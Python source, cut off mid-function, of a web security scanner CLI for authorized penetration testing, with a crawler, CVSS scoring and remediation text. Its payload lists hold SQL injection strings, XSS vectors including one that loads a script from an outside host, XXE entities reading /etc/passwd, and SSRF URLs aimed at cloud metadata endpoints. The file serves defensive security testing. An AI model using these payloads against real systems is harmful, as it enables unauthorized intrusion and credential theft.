#!/usr/bin/env python3
"""
Web Security Scanner CLI
A comprehensive security scanning tool for authorized penetration testing.

DISCLAIMER: This tool is for authorized security testing only.
Only use on systems you have explicit permission to test.
"""

import sys
import requests
import ssl
import socket
from urllib.parse import urlparse
from typing import Dict, List, Any, Optional
import json
from datetime import datetime
from pathlib import Path
import re
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock
import logging

import typer
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
from rich.markdown import Markdown
from rich import box
from rich.text import Text

from bs4 import BeautifulSoup
from urllib.parse import urljoin, urlparse, parse_qs
from collections import deque
import time
import random
import jwt
import base64
from jinja2 import Environment, FileSystemLoader
# weasyprint imported lazily when PDF generation is needed

app = typer.Typer(
    name="secscanner",
    help="Web Security Scanner - For authorized penetration testing only",
    add_completion=False,
)

console = Console()


class SessionManager:
    """Manages HTTP sessions with connection pooling, authentication, and proxy support"""

    def __init__(self,
                 max_workers: int = 5,
                 timeout: int = 10,
                 proxy: Optional[str] = None,
                 verify_ssl: bool = True,
                 auth_type: Optional[str] = None,
                 auth_credentials: Optional[Dict[str, str]] = None,
                 custom_headers: Optional[Dict[str, str]] = None):

        self.max_workers = max_workers
        self.timeout = timeout
        self.verify_ssl = verify_ssl
        self.lock = Lock()

        # Create session with connection pooling
        self.session = requests.Session()

        # Configure session adapter for connection pooling
        adapter = requests.adapters.HTTPAdapter(
            pool_connections=max_workers,
            pool_maxsize=max_workers * 2,
            max_retries=3
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        # Set proxy if provided
        if proxy:
            self.session.proxies = {
                'http': proxy,
                'https': proxy
            }

        # Set SSL verification
        self.session.verify = verify_ssl

        # Set custom headers
        if custom_headers:
            self.session.headers.update(custom_headers)

        # Set authentication
        if auth_type and auth_credentials:
            if auth_type == 'basic':
                from requests.auth import HTTPBasicAuth
                self.session.auth = HTTPBasicAuth(
                    auth_credentials.get('username', ''),
                    auth_credentials.get('password', '')
                )
            elif auth_type == 'bearer':
                self.session.headers['Authorization'] = f"Bearer {auth_credentials.get('token', '')}"

        # Track authentication state
        self.authenticated = False
        self.auth_cookies = None

    def authenticate_form(self, login_url: str, username: str, password: str,
                         username_field: str = 'username',
                         password_field: str = 'password') -> bool:
        """Authenticate using form-based login"""
        try:
            login_data = {
                username_field: username,
                password_field: password
            }

            response = self.session.post(login_url, data=login_data, timeout=self.timeout)

            # Check if login was successful (status code and cookies)
            if response.status_code == 200 and len(self.session.cookies) > 0:
                self.authenticated = True
                self.auth_cookies = self.session.cookies
                return True

            return False

        except Exception as e:
            console.print(f"[red]Authentication failed: {e}[/red]")
            return False

    def get(self, url: str, **kwargs) -> requests.Response:
        """Thread-safe GET request"""
        kwargs.setdefault('timeout', self.timeout)
        with self.lock:
            return self.session.get(url, **kwargs)

    def post(self, url: str, **kwargs) -> requests.Response:
        """Thread-safe POST request"""
        kwargs.setdefault('timeout', self.timeout)
        with self.lock:
            return self.session.post(url, **kwargs)

    def close(self):
        """Close session and cleanup"""
        self.session.close()


class Crawler:
    """Web crawler for discovering endpoints, forms, and parameters"""

    def __init__(self, base_url: str, max_depth: int = 3, delay: float = 0.5, verbose: bool = False):
        self.base_url = base_url.rstrip('/')
        self.max_depth = max_depth
        self.delay = delay
        self.verbose = verbose

        parsed = urlparse(self.base_url)
        self.base_domain = parsed.netloc

        self.visited_urls = set()
        self.discovered_urls = set()
        self.forms = []
        self.parameters = set()

        # User agents for rotation
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
        ]

    def get_random_user_agent(self) -> str:
        """Get a random user agent for stealth"""
        return random.choice(self.user_agents)

    def extract_links(self, html: str, base_url: str) -> List[str]:
        """Extract all links from HTML"""
        links = []
        try:
            soup = BeautifulSoup(html, 'lxml')
            for tag in soup.find_all(['a', 'link', 'area']):
                href = tag.get('href')
                if href:
                    absolute_url = urljoin(base_url, href)
                    # Only include URLs from the same domain
                    if urlparse(absolute_url).netloc == self.base_domain:
                        # Remove fragment
                        absolute_url = absolute_url.split('#')[0]
                        if absolute_url and absolute_url not in self.visited_urls:
                            links.append(absolute_url)

            # Also check for links in script tags (SPA detection)
            for script in soup.find_all('script'):
                if script.string:
                    # Basic extraction of URLs from JavaScript (can be enhanced)
                    urls = re.findall(r'["\']([/][a-zA-Z0-9/_-]+)["\']', script.string)
                    for url in urls:
                        absolute_url = urljoin(base_url, url)
                        if urlparse(absolute_url).netloc == self.base_domain:
                            absolute_url = absolute_url.split('#')[0]
                            if absolute_url and absolute_url not in self.visited_urls:
                                links.append(absolute_url)

        except Exception as e:
            if self.verbose:
                console.print(f"[yellow]Error extracting links: {e}[/yellow]")

        return links

    def extract_forms(self, html: str, page_url: str) -> List[Dict]:
        """Extract all forms from HTML"""
        forms = []
        try:
            soup = BeautifulSoup(html, 'lxml')
            for form in soup.find_all('form'):
                form_data = {
                    'action': urljoin(page_url, form.get('action', page_url)),
                    'method': form.get('method', 'get').upper(),
                    'inputs': [],
                    'page_url': page_url
                }

                for input_tag in form.find_all(['input', 'textarea', 'select']):
                    input_data = {
                        'name': input_tag.get('name'),
                        'type': input_tag.get('type', 'text'),
                        'value': input_tag.get('value', '')
                    }
                    if input_data['name']:
                        form_data['inputs'].append(input_data)

                if form_data['inputs']:
                    forms.append(form_data)

        except Exception as e:
            if self.verbose:
                console.print(f"[yellow]Error extracting forms: {e}[/yellow]")

        return forms

    def extract_parameters(self, url: str) -> List[str]:
        """Extract URL parameters"""
        params = []
        try:
            parsed = urlparse(url)
            if parsed.query:
                query_params = parse_qs(parsed.query)
                params.extend(query_params.keys())
        except Exception as e:
            if self.verbose:
                console.print(f"[yellow]Error extracting parameters: {e}[/yellow]")

        return params

    def crawl(self) -> Dict[str, Any]:
        """Crawl the website using BFS"""
        console.print("\n[bold cyan]🕷️  Web Crawler[/bold cyan]")

        queue = deque([(self.base_url, 0)])  # (url, depth)
        self.visited_urls.add(self.base_url)

        results = {
            'urls': [],
            'forms': [],
            'parameters': [],
            'crawl_stats': {
                'total_urls': 0,
                'total_forms': 0,
                'total_parameters': 0
            }
        }

        with Progress(
            SpinnerColumn(),
            TextColumn("[progress.description]{task.description}"),
            console=console,
        ) as progress:
            task = progress.add_task("[cyan]Crawling website...", total=None)

            while queue:
                current_url, depth = queue.popleft()

                if depth > self.max_depth:
                    continue

                progress.update(task, description=f"[cyan]Crawling: {current_url[:60]}... (depth: {depth})")

                try:
                    # Rate limiting
                    if self.delay > 0:
                        time.sleep(self.delay)

                    # Request with random user agent
                    headers = {'User-Agent': self.get_random_user_agent()}
                    response = requests.get(current_url, headers=headers, timeout=10, allow_redirects=True)

                    if response.status_code != 200:
                        continue

                    # Only process HTML content
                    content_type = response.headers.get('Content-Type', '')
                    if 'text/html' not in content_type:
                        continue

                    html = response.text

                    # Extract links
                    links = self.extract_links(html, current_url)
                    for link in links:
                        if link not in self.visited_urls:
                            self.visited_urls.add(link)
                            self.discovered_urls.add(link)
                            queue.append((link, depth + 1))

                    # Extract forms
                    forms = self.extract_forms(html, current_url)
                    self.forms.extend(forms)

                    # Extract parameters
                    params = self.extract_parameters(current_url)
                    self.parameters.update(params)

                except requests.RequestException as e:
                    if self.verbose:
                        console.print(f"[yellow]Error crawling {current_url}: {e}[/yellow]")
                except Exception as e:
                    if self.verbose:
                        console.print(f"[yellow]Unexpected error: {e}[/yellow]")

        results['urls'] = list(self.discovered_urls)
        results['forms'] = self.forms
        results['parameters'] = list(self.parameters)
        results['crawl_stats']['total_urls'] = len(self.discovered_urls)
        results['crawl_stats']['total_forms'] = len(self.forms)
        results['crawl_stats']['total_parameters'] = len(self.parameters)

        # Print summary
        console.print(f"\n[green]✓[/green] Discovered {len(self.discovered_urls)} URLs")
        console.print(f"[green]✓[/green] Found {len(self.forms)} forms")
        console.print(f"[green]✓[/green] Extracted {len(self.parameters)} unique parameters")

        return results


class PayloadManager:
    """Manages security testing payloads for various attack vectors"""

    @staticmethod
    def get_sqli_payloads() -> Dict[str, List[str]]:
        """Get SQL injection payloads by type"""
        return {
            'error_based': [
                "'",
                "\"",
                "' OR '1'='1",
                "\" OR \"1\"=\"1",
                "' OR '1'='1' --",
                "' OR '1'='1' /*",
                "admin'--",
                "admin' #",
                "admin'/*",
                "' or 1=1--",
                "' or 1=1#",
                "' or 1=1/*",
                "') or '1'='1--",
                "') or ('1'='1--",
            ],
            'union_based': [
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--",
                "' UNION ALL SELECT NULL--",
                "' UNION ALL SELECT NULL,NULL--",
                "1' ORDER BY 1--",
                "1' ORDER BY 2--",
                "1' ORDER BY 3--",
            ],
            'boolean_based': [
                "' AND '1'='1",
                "' AND '1'='2",
                "' AND 1=1--",
                "' AND 1=2--",
                "1 AND 1=1",
                "1 AND 1=2",
            ],
            'time_based': [
                "'; WAITFOR DELAY '0:0:5'--",
                "'; SELECT SLEEP(5)--",
                "' AND SLEEP(5)--",
                "1' AND SLEEP(5)--",
                "'; pg_sleep(5)--",
                "' || pg_sleep(5)--",
            ]
        }

    @staticmethod
    def get_xss_payloads() -> Dict[str, List[str]]:
        """Get XSS payloads by context"""
        return {
            'html_context': [
                "<script>alert('XSS')</script>",
                "<img src=x onerror=alert('XSS')>",
                "<svg/onload=alert('XSS')>",
                "<iframe src=javascript:alert('XSS')>",
                "<body onload=alert('XSS')>",
                "<input onfocus=alert('XSS') autofocus>",
                "<marquee onstart=alert('XSS')>",
                "<details open ontoggle=alert('XSS')>",
            ],
            'attribute_context': [
                "' onmouseover='alert(1)'",
                "\" onmouseover=\"alert(1)\"",
                "' onfocus='alert(1)' autofocus='",
                "' onclick='alert(1)'",
                "' onerror='alert(1)'",
            ],
            'javascript_context': [
                "'-alert(1)-'",
                "';alert(1);//",
                "</script><script>alert(1)</script>",
                "';alert(String.fromCharCode(88,83,83))//",
            ],
            'url_context': [
                "javascript:alert('XSS')",
                "data:text/html,<script>alert('XSS')</script>",
                "vbscript:alert('XSS')",
            ],
            'bypass_filters': [
                "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
                "<IMG SRC=\"javascript:alert('XSS');\">",
                "<IMG SRC=javascript:alert('XSS')>",
                "<IMG SRC=JaVaScRiPt:alert('XSS')>",
                "<IMG SRC=`javascript:alert('XSS')`>",
                "<IMG \"\"\"><SCRIPT>alert('XSS')</SCRIPT>\">",
                "<SCRIPT SRC=http://xss.rocks/xss.js></SCRIPT>",
                "<<SCRIPT>alert('XSS');//<</SCRIPT>",
                "<iframe src=\"data:text/html,<script>alert('XSS')</script>\"></iframe>",
                "<svg><script>alert('XSS')</script></svg>",
            ]
        }

    @staticmethod
    def get_xxe_payloads() -> List[str]:
        """Get XXE (XML External Entity) payloads"""
        return [
            """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>""",
            """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<root>&xxe;</root>""",
            """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>""",
            """<?xml version="1.0"?>
<!DOCTYPE data [
<!ELEMENT data ANY >
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd" >
]>
<data>&xxe;</data>""",
        ]

    @staticmethod
    def get_ssrf_payloads() -> List[str]:
        """Get SSRF (Server-Side Request Forgery) payloads"""
        return [
            "http://127.0.0.1",
            "http://localhost",
            "http://[::1]",
            "http://169.254.169.254/latest/meta-data/",  # AWS metadata
            "http://metadata.google.internal/computeMetadata/v1/",  # GCP metadata
            "http://169.254.169.254/metadata/v1/",  # Azure metadata
            "http://0.0.0.0",
            "http://10.0.0.1",
            "http://192.168.0.1",
            "http://172.16.0.1",
            "file:///etc/passwd",
            "file:///c:/windows/win.ini",
        ]


class ReportGenerator:
    """Generate professional security reports with CVSS scoring"""

    @staticmethod
    def calculate_cvss_score(vuln_type: str, severity: str) -> tuple:
        """Calculate CVSS v3.1 score and severity rating"""
        # Simplified CVSS scoring based on vulnerability type and severity
        cvss_mapping = {
            'CRITICAL': {
                'SQL Injection': 9.8,
                'XML External Entity (XXE)': 9.1,
                'Server-Side Request Forgery (SSRF)': 9.1,
                'JWT Security': 9.0,
            },
            'HIGH': {
                'Cross-Site Scripting (XSS)': 7.5,
                'SSL/TLS': 7.4,
                'Content Security Policy': 7.2,
                'JWT Security': 7.5,
                'Security Headers': 6.5,
            },
            'MEDIUM': {
                'Security Headers': 5.3,
                'Cookie Security': 5.3,
                'CSRF': 6.5,
                'SSL/TLS': 5.3,
            },
            'LOW': {
                'Information Disclosure': 3.7,
                'Security Headers': 3.1,
            }
        }

        score = cvss_mapping.get(severity, {}).get(vuln_type, 0.0)

        # Determine severity from score if not in mapping
        if score == 0.0:
            if severity == 'CRITICAL':
                score = 9.0
            elif severity == 'HIGH':
                score = 7.0
            elif severity == 'MEDIUM':
                score = 5.0
            else:
                score = 3.0

        # Determine severity rating from score
        if score >= 9.0:
            cvss_severity = 'CRITICAL'
        elif score >= 7.0:
            cvss_severity = 'HIGH'
        elif score >= 4.0:
            cvss_severity = 'MEDIUM'
        else:
            cvss_severity = 'LOW'

        return round(score, 1), cvss_severity

    @staticmethod
    def get_remediation(vuln_type: str) -> str:
        """Get remediation recommendations for vulnerability type"""
        remediations = {
            'SQL Injection': (
                "Use parameterized queries (prepared statements) instead of string concatenation. "
                "Implement input validation and sanitization. Use ORM frameworks that handle SQL safely. "
                "Apply least privilege principle to database accounts. Enable WAF rules for SQL injection."
            ),
            'Cross-Site Scripting (XSS)': (
                "Implement proper output encoding based on context (HTML, JavaScript, URL). "
                "Use Content Security Policy (CSP) headers to restrict script execution. "
                "Validate and sanitize all user inputs. Use modern frameworks with automatic XSS protection. "
                "Set HttpOnly and Secure flags on cookies."
            ),
            'XML External Entity (XXE)': (
                "Disable XML external entity processing in all XML parsers. "
                "Use less complex data formats like JSON when possible. "
                "Update XML processors to the latest versions. "
                "Implement input validation for XML content."
            ),
            'Server-Side Request Forgery (SSRF)': (
                "Implement allowlist for remote resource URLs. "
                "Validate and sanitize all user-supplied URLs. "
                "Disable unused URL schemas (file://, gopher://, etc.). "
                "Use network segmentation to isolate sensitive internal services. "
                "Implement egress filtering."
            ),
            'Security Headers': (
                "Implement all recommended security headers: Strict-Transport-Security (HSTS), "
                "X-Frame-Options, X-Content-Type-Options, Content-Security-Policy, "
                "X-XSS-Protection, and Referrer-Policy. Configure headers with secure values."
            ),
            'SSL/TLS': (
                "Use TLS 1.2 or higher. Disable SSLv2, SSLv3, TLS 1.0, and TLS 1.1. "
                "Use strong cipher suites (AES-GCM, ChaCha20). "
                "Implement HSTS with long max-age. Keep certificates up to date. "
                "Use 2048-bit or larger RSA keys."
            ),
            'Cookie Security': (
                "Set Secure flag on all cookies for HTTPS sites. "
                "Set HttpOnly flag to prevent JavaScript access. "
                "Use SameSite=Strict or SameSite=Lax to prevent CSRF. "
                "Implement proper session timeout and rotation."
            ),
            'CSRF': (
                "Implement anti-CSRF tokens for all state-changing operations. "
                "Use SameSite cookie attribute. Verify Origin and Referer headers. "
                "Require re-authentication for sensitive actions. "
                "Use framework-provided CSRF protection."
            ),
            'JWT Security': (
                "Use strong algorithms (RS256, ES256) instead of HS256 or none. "
                "Always verify JWT signatures. Implement token expiration (exp claim). "
                "Use short-lived tokens with refresh token mechanism. "
                "Validate all claims (iss, aud, exp, nbf). Store secrets securely."
            ),
            'Information Disclosure': (
                "Remove or restrict access to sensitive files (.env, .git, config files). "
                "Disable directory listing. Remove server version headers. "
                "Implement proper error handling without exposing internal details. "
                "Use robots.txt and security.txt appropriately."
            ),
        }

        return remediations.get(vuln_type, "Follow OWASP guidelines and security best practices for this vulnerability type.")

    def generate_html(self, results: Dict[str, Any], output_path: Path) -> bool:
        """Generate HTML report from scan results"""
        try:
            # Calculate CVSS scores and add remediation
            vulnerabilities = results.get('vulnerabilities', [])
            for vuln in vulnerabilities:
                cvss_score, cvss_severity = self.calculate_cvss_score(vuln['type'], vuln['severity'])
                vuln['cvss_score'] = cvss_score
                vuln['cvss_severity'] = cvss_severity
                vuln['remediation'] = self.get_remediation(vuln['type'])

            # Count vulnerabilities by severity
            severity_counts = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0}
            for vuln in vulnerabilities:
                severity_counts[vuln['severity']] += 1

            # Set up Jinja2 template environment
            template_dir = Path(__file__).parent / 'templates'
            env = Environment(loader=FileSystemLoader(str(template_dir)))
            template = env.get_template('report.html')

            # Render template
            html_content = template.render(
                target=results.get('target', 'Unknown'),
                scan_time=results.get('scan_time', 'Unknown'),
                vulnerabilities=vulnerabilities,
                total_vulnerabilities=len(vulnerabilities),
                severity_counts=severity_counts,
                crawl_data=results.get('crawl_data', {})
            )

            # Write to file
            with open(output_path, 'w', encoding='utf-8') as f:
                f.write(html_content)

            return True

        except Exception as e:
            console.print(f"[red]Error generating HTML report: {e}[/red]")
            return False

    def generate_pdf(self, results: Dict[str, Any], output_path: Path) -> bool:
        """Generate PDF report from scan results"""
        try:
            # Lazy import of weasyprint (requires system libraries)
            try:
                import weasyprint
            except (ImportError, OSError) as e:
                console.print("[red]PDF export requires WeasyPrint with system libraries.[/red]")
                console.print("[yellow]Install system dependencies:[/yellow]")
                console.print("  macOS:   brew install cairo pango gdk-pixbuf libffi")
                console.print("  Ubuntu:  sudo apt-get install libcairo2 libpango-1.0-0 libgdk-pixbuf2.0-0")
                console.print("\n[yellow]Or use HTML report instead:[/yellow]")
                console.print(f"  python scanner.py scan <target> --html-report {output_path.with_suffix('.html')}")
                return False

            # First generate HTML
            html_path = output_path.with_suffix('.html')
            if not self.generate_html(results, html_path):
                return False

            # Convert HTML to PDF using WeasyPrint
            with console.status("[bold blue]Converting HTML to PDF..."):
                weasyprint.HTML(filename=str(html_path)).write_pdf(str(output_path))

            # Clean up temporary HTML file
            html_path.unlink()

            return True

        except Exception as e:
            console.print(f"[red]Error generating PDF report: {e}[/red]")
            return False


class SecurityScanner:
    """Main security scanner class"""

    def __init__(self,
                 target_url: str,
                 verbose: bool = False,
                 crawl_depth: int = 2,
                 crawl_delay: float = 0.5,
                 threads: int = 5,
                 timeout: int = 10,
                 proxy: Optional[str] = None,
                 verify_ssl: bool = True,
                 auth_type: Optional[str] = None,
                 auth_credentials: Optional[Dict[str, str]] = None,
                 custom_headers: Optional[Dict[str, str]] = None):

        self.target_url = target_url
        self.verbose = verbose
        self.crawl_depth = crawl_depth
        self.crawl_delay = crawl_delay
        self.threads = threads
        self.timeout = timeout

        self.results = {
            'target': target_url,
            'scan_time': datetime.now().isoformat(),
            'vulnerabilities': [],
            'crawl_data': {},
            'scan_config': {
                'threads': threads,
                'timeout': timeout,
                'proxy': proxy is not None,
                'ssl_verify': verify_ssl,
                'authenticated': auth_type is not None
            }
        }

        # Parse URL
        parsed = urlparse(target_url)
        if not parsed.scheme:
            self.target_url = f"https://{target_url}"
            parsed = urlparse(self.target_url)

        self.hostname = parsed.netloc or parsed.path
        self.scheme = parsed.scheme

        # Initialize session manager
        self.session_manager = SessionManager(
            max_workers=threads,
            timeout=timeout,
            proxy=proxy,
            verify_ssl=verify_ssl,
            auth_type=auth_type,
            auth_credentials=auth_credentials,
            custom_headers=custom_headers
        )

        # Crawl data storage
        self.discovered_urls = []
        self.discovered_forms = []
        self.discovered_parameters = []

        # Thread safety
        self.vuln_lock = Lock()

    def log(self, message: str, level: str = "info"):
        """Print formatted log messages using Rich"""
        if level == "error":
            console.print(f"[red bold]✗[/red bold] {message}")
        elif level == "warning":
            console.print(f"[yellow bold]![/yellow bold] {message}")
        elif level == "success":
            console.print(f"[green bold]✓[/green bold] {message}")
        elif level == "info":
            console.print(f"[blue bold]ℹ[/blue bold] {message}")

    def add_vulnerability(self, severity: str, vuln_type: str, description: str, details: Dict = None):
        """Add a vulnerability to the results (thread-safe)"""
        with self.vuln_lock:
            self.results['vulnerabilities'].append({
                'severity': severity,
                'type': vuln_type,
                'description': description,
                'details': details or {},
                'timestamp': datetime.now().isoformat()
            })

    def make_request_with_retry(self, method: str, url: str, max_retries: int = 3, **kwargs) -> Optional[requests.Response]:
        """Make HTTP request with exponential backoff retry logic"""
        for attempt in range(max_retries):
            try:
                if method.upper() == 'GET':
                    response = self.session_manager.get(url, **kwargs)
                elif method.upper() == 'POST':
                    response = self.session_manager.post(url, **kwargs)
                else:
                    return None

                return response

            except requests.Timeout:
                if attempt < max_retries - 1:
                    wait_time = (2 ** attempt) * 0.5  # Exponential backoff
                    if self.verbose:
                        console.print(f"[yellow]Timeout on {url}, retrying in {wait_time}s... (attempt {attempt + 1}/{max_retries})[/yellow]")
                    time.sleep(wait_time)
                else:
                    if self.verbose:
                        console.print(f"[red]Request timed out after {max_retries} attempts: {url}[/red]")
                    return None

            except requests.RequestException as e:
                if attempt < max_retries - 1:
                    wait_time = (2 ** attempt) * 0.5
                    if self.verbose:
                        console.print(f"[yellow]Request failed: {e}, retrying in {wait_time}s...[/yellow]")
                    time.sleep(wait_time)
                else:
                    if self.verbose:
                        console.print(f"[red]Request failed after {max_retries} attempts: {e}[/red]")
                    return None

        return None

    def execute_parallel_requests(self, test_cases: List[Dict[str, Any]], test_function) -> List[Any]:
        """Execute test cases in parallel using thread pool"""
        results = []

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            # Submit all test cases
            future_to_test = {
                executor.submit(test_function, test_case): test_case
                for test_case in test_cases
            }

            # Process completed futures
            for future in as_completed(future_to_test):
                test_case = future_to_test[future]
                try:
                    result = future.result()
                    if result:
                        results.append(result)
                except Exception as e:
                    if self.verbose:
                        console.print(f"[red]Thread execution error: {e}[/red]")

        return results

    def verify_vulnerability(self, test_url: str, payload: str, vuln_type: str) -> Dict[str, Any]:
        """Verify vulnerability with multiple techniques to reduce false positives"""
        verification = {
            'confirmed': False,
            'confidence': 0.0,
            'evidence': []
        }

        try:
            # Get baseline response (without payload)
            baseline_url = test_url.replace(payload, 'BASELINE_TEST')
            baseline = self.make_request_with_retry('GET', baseline_url, max_retries=2)

            # Get payload response
            payload_response = self.make_request_with_retry('GET', test_url, max_retries=2)

            if not baseline or not payload_response:
                return verification

            # Verification techniques based on vulnerability type
            if vuln_type == 'sqli':
                # Check for error messages
                error_indicators = ['sql', 'mysql', 'sqlite', 'postgresql', 'ora-', 'syntax error', 'odbc', 'jdbc']
                error_count = sum(1 for indicator in error_indicators if indicator in payload_response.text.lower())

                if error_count > 0:
                    verification['evidence'].append(f"SQL error indicators found: {error_count}")
                    verification['confidence'] += 0.3 * error_count

                # Check for response time differences (time-based SQLi)
                if hasattr(payload_response, 'elapsed') and hasattr(baseline, 'elapsed'):
                    time_diff = abs(payload_response.elapsed.total_seconds() - baseline.elapsed.total_seconds())
                    if time_diff > 3:  # Significant delay
                        verification['evidence'].append(f"Time delay detected: {time_diff}s")
                        verification['confidence'] += 0.5

                # Check for content length differences (boolean-based SQLi)
                len_diff = abs(len(payload_response.text) - len(baseline.text))
                if len_diff > 100:
                    verification['evidence'].append(f"Content length difference: {len_diff} bytes")
                    verification['confidence'] += 0.2

            elif vuln_type == 'xss':
                # Check for exact payload reflection
                if payload in payload_response.text:
                    verification['evidence'].append("Exact payload reflection")
                    verification['confidence'] += 0.6

                    # Check if CSP is blocking
                    csp = payload_response.headers.get('Content-Security-Policy', '')
                    if not csp or 'unsafe-inline' in csp:
                        verification['evidence'].append("No effective CSP protection")
                        verification['confidence'] += 0.3
                    else:
                        verification['evidence'].append("CSP may block execution")
                        verification['confidence'] -= 0.2

            # Confirm if confidence is high enough
            if verification['confidence'] >= 0.5:
                verification['confirmed'] = True

        except Exception as e:
            if self.verbose:
                console.print(f"[yellow]Verification error: {e}[/yellow]")

        return verification

    def crawl_site(self) -> Dict[str, Any]:
        """Crawl the target website to discover endpoints, forms, and parameters"""
        crawler = Crawler(
            base_url=self.target_url,
            max_depth=self.crawl_depth,
            delay=self.crawl_delay,
            verbose=self.verbose
        )

        crawl_results = crawler.crawl()

        # Store crawl data
        self.discovered_urls = crawl_results['urls']
        self.discovered_forms = crawl_results['forms']
        self.discovered_parameters = crawl_results['parameters']
        self.results['crawl_data'] = crawl_results

        return crawl_results

    def scan_ssl_tls(self) -> Dict[str, Any]:
        """Scan for SSL/TLS vulnerabilities"""
        console.print("\n[bold cyan]🔒 SSL/TLS Security Scan[/bold cyan]")
        results = {}

        if self.scheme != 'https':
            self.log("Target is not using HTTPS", "warning")
            self.add_vulnerability("HIGH", "SSL/TLS", "Website not using HTTPS",
                                  {"issue": "No SSL/TLS encryption"})
            return results

        try:
            with console.status("[bold blue]Checking SSL/TLS configuration..."):
                context = ssl.create_default_context()
                with socket.create_connection((self.hostname, 443), timeout=5) as sock:
                    with context.wrap_socket(sock, server_hostname=self.hostname) as ssock:
                        cert = ssock.getpeercert()
                        protocol = ssock.version()
                        cipher = ssock.cipher()

                        results['protocol'] = protocol
                        results['cipher'] = cipher[0] if cipher else None
                        results['cert_subject'] = dict(x[0] for x in cert.get('subject', []))
                        results['cert_issuer'] = dict(x[0] for x in cert.get('issuer', []))

                        # Check protocol version
                        if protocol in ['TLSv1', 'TLSv1.1', 'SSLv2', 'SSLv3']:
                            self.log(f"Weak TLS protocol: {protocol}", "warning")
                            self.add_vulnerability("MEDIUM", "SSL/TLS",
                                                  f"Weak protocol version: {protocol}",
                                                  {"protocol": protocol})
                        else:
                            self.log(f"TLS protocol: [green]{protocol}[/green]", "success")

                        # Check cipher strength
                        if cipher and ('RC4' in cipher[0] or 'DES' in cipher[0] or 'NULL' in cipher[0]):
                            self.log(f"Weak cipher: {cipher[0]}", "warning")
                            self.add_vulnerability("MEDIUM", "SSL/TLS",
                                                  f"Weak cipher suite: {cipher[0]}",
                                                  {"cipher": cipher[0]})
                        else:
                            self.log(f"Cipher suite: [green]{cipher[0] if cipher else 'Unknown'}[/green]", "success")

        except ssl.SSLError as e:
            self.log(f"SSL Error: {e}", "error")
            results['error'] = str(e)
        except socket.gaierror:
            self.log(f"Could not resolve hostname: {self.hostname}", "error")
        except Exception as e:
            self.log(f"SSL/TLS scan error: {e}", "error")
            results['error'] = str(e)

        return results

    def scan_security_headers(self) -> Dict[str, Any]:
        """Scan for missing or misconfigured security headers"""
        console.print("\n[bold cyan]🛡️  Security Headers Scan[/bold cyan]")
        results = {}

        try:
            with console.status("[bold blue]Analyzing HTTP headers..."):
                response = requests.get(self.target_url, timeout=10, allow_redirects=True)
                headers = response.headers
                results['headers'] = dict(headers)

            # Critical security headers to check
            security_headers = {
                'Strict-Transport-Security': ('HSTS not set - vulnerable to downgrade attacks', 'HIGH'),
                'X-Frame-Options': ('Missing - vulnerable to clickjacking', 'MEDIUM'),
                'X-Content-Type-Options': ('Missing - vulnerable to MIME sniffing', 'MEDIUM'),
                'Content-Security-Policy': ('CSP not set - vulnerable to XSS', 'HIGH'),
                'X-XSS-Protection': ('Missing - XSS protection disabled', 'MEDIUM'),
                'Referrer-Policy': ('Missing - referrer information may leak', 'MEDIUM'),
                'Permissions-Policy': ('Missing - browser features not restricted', 'MEDIUM')
            }

            # Create a table for headers
            table = Table(title="Security Headers Status", box=box.ROUNDED)
            table.add_column("Header", style="cyan", no_wrap=True)
            table.add_column("Status", justify="center")
            table.add_column("Value", style="dim")

            missing_headers = []
            for header, (description, severity) in security_headers.items():
                if header not in headers:
                    missing_headers.append(header)
                    table.add_row(
                        header,
                        "[red]Missing[/red]",
                        description
                    )
                    self.add_vulnerability(severity, "Security Headers",
                                          description, {"header": header})
                else:
                    value = headers[header]
                    # Truncate long values
                    display_value = value if len(value) < 50 else value[:47] + "..."
                    table.add_row(
                        header,
                        "[green]Present[/green]",
                        display_value
                    )

            console.print(table)
            results['missing_headers'] = missing_headers

        except requests.RequestException as e:
            self.log(f"Request error: {e}", "error")
            results['error'] = str(e)

        return results

    def scan_owasp_vulnerabilities(self) -> Dict[str, Any]:
        """Scan for common OWASP Top 10 vulnerabilities"""
        console.print("\n[bold cyan]⚠️  OWASP Vulnerability Scan[/bold cyan]")
        results = {}

        try:
            with console.status("[bold blue]Testing for XSS vulnerabilities..."):
                response = requests.get(self.target_url, timeout=10)

                # Check for reflected content (basic XSS test)
                test_param = "?test=<script>alert('xss')</script>"
                test_url = self.target_url + test_param

                try:
                    xss_response = requests.get(test_url, timeout=5)
                    if '<script>alert' in xss_response.text:
                        self.log("Possible XSS vulnerability detected!", "warning")
                        self.add_vulnerability("HIGH", "XSS",
                                              "Reflected XSS - user input reflected in response",
                                              {"test_url": test_url})
                    else:
                        self.log("No obvious XSS vulnerabilities", "success")
                except:
                    pass

            with console.status("[bold blue]Testing for SQL injection..."):
                # Check for error-based SQL injection indicators
                sqli_test = self.target_url + "?id=1'"
                try:
                    sqli_response = requests.get(sqli_test, timeout=5)
                    error_indicators = ['sql', 'mysql', 'sqlite', 'postgresql', 'ora-', 'syntax error']

